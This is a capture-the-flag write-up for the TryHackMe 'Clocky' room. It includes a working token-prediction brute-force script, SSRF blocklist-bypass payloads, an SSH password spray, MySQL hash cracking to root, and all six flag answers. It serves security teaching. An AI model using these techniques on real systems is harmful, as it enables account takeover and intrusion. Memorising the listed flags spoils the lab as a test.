# TryHackMe — Clocky

> A box about time. robots.txt and a leaked source zip hand over the first two flags and the whole Flask app. The app's password-reset token is a SHA-1 of the server clock, so it can be predicted. The admin dashboard has an SSRF whose localhost blocklist falls to a hex IP, and it reaches an internal Apache holding a database dump. A reused password gives SSH. From there, an `.env` file opens MySQL, a crackable `caching_sha2_password` hash comes out of `mysql.user`, and that same password works for root.

## Recon

Recon ran with my own tool, [soul-toolkit](https://github.com/Soulsagate/soul-toolkit) (`toolkit recon <target-ip> --room "Clocky"`).

| Port | Service |
|---|---|
| 22/tcp | OpenSSH 8.2p1 (Ubuntu) |
| 80/tcp | Apache 2.4.41, 403 from outside |
| 8000/tcp | nginx 1.18.0, 403 on `/`, has a robots.txt |
| 8080/tcp | Werkzeug 2.2.3 / Flask, which only came up a few minutes after boot |

The first full port scan missed 8080 because the Flask app starts late. **Rescan a few minutes in** on boxes like this.

## Flags 1 and 2: robots.txt and the source zip

`http://<target-ip>:8000/robots.txt` holds **flag 1** and three disallowed patterns:

```
Disallow: /*.sql$
Disallow: /*.zip$
Disallow: /*.bak$
```

That is a list of extensions to fuzz. `/index.zip` exists:

```bash
curl -s http://<target-ip>:8000/index.zip -o index.zip && unzip index.zip
```

It contains `flag2.txt` (**flag 2**) and `app.py`, the source of the Flask app on 8080.

## Flag 3: predicting the reset token

`app.py` has `/administrator` (login), `/forgot_password` and `/password_reset`. The reset token is built like this:

```python
value = datetime.datetime.now()
lnk = str(value)[:-4] + " . " + username.upper()
token = hashlib.sha1(lnk.encode("utf-8")).hexdigest()
```

`str(datetime.now())[:-4]` cuts the microseconds down to hundredths of a second. The only secret is therefore the server time to 0.01 s. That time is already in the HTTP `Date` header of the reset response, accurate to the second. Each second leaves just 100 candidates.

The template in the zip shows the reset URL as `?TEMPORARY=`, but that's a placeholder. Fuzzing the parameter name shows that `token` is the one that answers "Invalid token". The script below:

- requests a reset for `administrator`;
- reads the `Date` header;
- hashes every 10 ms stamp in a ±3 s window;
- tries them in parallel.

```python
#!/usr/bin/env python3
# usage: python3 clocky_reset.py <target> <param> <username> [window_seconds] [tz_offset_hours]
import sys, hashlib, datetime, requests
from email.utils import parsedate_to_datetime
from concurrent.futures import ThreadPoolExecutor
T, PARAM, USER = sys.argv[1], sys.argv[2], sys.argv[3].lower()
WIN = float(sys.argv[4]) if len(sys.argv) > 4 else 3
OFF = float(sys.argv[5]) if len(sys.argv) > 5 else 0
BASE = f"http://{T}:8080"
r = requests.post(f"{BASE}/forgot_password", data={"username": USER}, timeout=15)
srv = parsedate_to_datetime(r.headers["Date"]).replace(tzinfo=None) + datetime.timedelta(hours=OFF)
cands = []
t = srv - datetime.timedelta(seconds=WIN)
end = srv + datetime.timedelta(seconds=WIN + 1)
while t < end:
    stamp = t.strftime("%Y-%m-%d %H:%M:%S.%f")[:-4]
    cands.append((stamp, hashlib.sha1(f"{stamp} . {USER.upper()}".encode()).hexdigest()))
    t += datetime.timedelta(milliseconds=10)
def check(c):
    stamp, tok = c
    try:
        body = requests.get(f"{BASE}/password_reset", params={PARAM: tok}, timeout=15).text
    except requests.RequestException:
        return None
    return (stamp, tok) if "Invalid" not in body else None
with ThreadPoolExecutor(20) as ex:
    for res in ex.map(check, cands):
        if res:
            print(f"[+] {BASE}/password_reset?{PARAM}={res[1]}  (time {res[0]})")
            sys.exit(0)
print("[-] no hit - widen the window or try a timezone offset")
sys.exit(1)
```

```bash
python3 clocky_reset.py <target-ip> token administrator
```

It hits within a few hundred requests. Opening the link sets a new admin password, and logging in at `/administrator` shows **flag 3** on the dashboard.

## Flag 4: SSRF through the dashboard

The dashboard form posts a single field, `location`, to `/dashboard`, and the server fetches that URL. A blocklist rejects the usual ways of writing localhost:

| Payload | Result |
|---|---|
| `http://127.0.0.1/`, `localhost`, `127.1`, `0.0.0.0` | blocked, the dashboard comes back unchanged |
| `http://2130706433/` (decimal) | passes the filter, Apache returns 400 |
| `http://0x7f000001/` (hex) | passes, returns "Internal dev storage" |

The hex form reaches the internal Apache on port 80, the one that answers 403 from outside. Fuzzing paths through the SSRF only turned up `server-status`, which showed nothing but my own requests. The robots.txt hint was the better guide: `.sql`.

```bash
curl -s -b 'session=<cookie>' -d 'location=http://0x7f000001/database.sql' http://<target-ip>:8080/dashboard
```

`database.sql` holds **flag 4**, plus two credentials:

- a MySQL password for `clocky_user` that turns out to be stale;
- the plaintext web password for `administrator`.

## Flag 5: password reuse into SSH

The `administrator` password isn't a Linux account, but it may be reused, so I sprayed it at SSH against the users named in the app and dump:

```bash
hydra -L users.txt -p '<administrator-password>' ssh://<target-ip>
```

It works for **clarice**. **Flag 5** is in `~/flag5.txt`.

## Flag 6: MySQL hash to root

`toolkit privesc --ssh clarice@<target-ip>` found no sudo rights, SUID binaries, capabilities or writable units. Its two leads were weak:

- a Dirty Pipe match based only on the version number, which is a false positive on Ubuntu's 5.15.0-138;
- a credentials list headed by library files.

The real lead was in `~/app`: `.env` holds the **current** database password (`db=...`). It differs from the one in `database.sql`, and `clocky_user` has `GRANT ALL`, so it can read the MySQL account table:

```bash
mysql -u clocky_user -p'<env-db-password>' -e "SELECT user,host,plugin,HEX(authentication_string) FROM mysql.user;"
```

MySQL root uses `auth_socket`, so it has no hash. A `dev` account does have one, in `caching_sha2_password` format. Read as raw bytes, the field is laid out like this:

```
$A$005$ | 20-byte salt | 43-char hash
```

Hashcat mode 7401 wants it as `$mysql$A$005*<salt hex>*<hash hex>`. This converts the HEX column:

```python
b = bytes.fromhex(hexstr)
print(f"$mysql$A$005*{b[7:27].hex().upper()}*{b[27:].hex().upper()}")
```

The same conversion can run inside MySQL:

```sql
SELECT user, CONCAT('$mysql', LEFT(authentication_string,6), '*',
       INSERT(HEX(SUBSTR(authentication_string,8)),41,0,'*'))
FROM mysql.user WHERE plugin='caching_sha2_password'
  AND authentication_string NOT LIKE '%INVALIDSALTANDPASSWORD%';
```

```bash
hashcat -m 7401 dev.hash rockyou.txt
```

Both `dev` hashes (`%` and `localhost`) cracked in seconds to `armadillo`. There's no `dev` Linux user to log in as, but the password is reused for root:

```bash
su root    # armadillo
cat /root/flag6.txt
```

## Answers

| Question | Answer |
|---|---|
| Flag 1 | `THM{14b45bb9eefdb584b79063eca6a31b7a}` |
| Flag 2 | `THM{1d3d62de34a3692518d03ec474159eaf}` |
| Flag 3 | `THM{ee68e42f755f6ebbcd89439432d7b462}` |
| Flag 4 | `THM{350020dc1a53e50e1e92bac2c35dd0a2}` |
| Flag 5 | `THM{e57dfa35e62d518cfd215dd7729d0877}` |
| Flag 6 | `THM{6ad86ac1463ea8afbe0edd6cdd708f36}` |

## Takeaways

- **A timestamp is not a secret.** `sha1(now())` has only about 100 possible values per second, and the server prints its own clock in the `Date` header. Reset tokens need `secrets.token_urlsafe()`.
- **robots.txt is a hint list.** Three disallowed extensions pointed straight at `index.zip` and later at `database.sql` through the SSRF.
- **A blocklist is not SSRF protection.** Hex, decimal, short forms and DNS tricks all encode 127.0.0.1. The fix is to resolve the host and refuse private and loopback ranges after resolution, or to use an allowlist.
- **Check the `.env` file, not just the dump.** The password in `database.sql` was stale. The live one sat in the app's `.env` under a key that didn't say "password", which is exactly what keyword-based credential sweeps miss.
- **MySQL `caching_sha2_password` hashes crack with hashcat mode 7401** after a simple reformat. `GRANT ALL` on a database user means the whole account table can be read.
- **Password reuse ran the whole chain**: the web admin password worked for SSH, and the MySQL password worked for root.
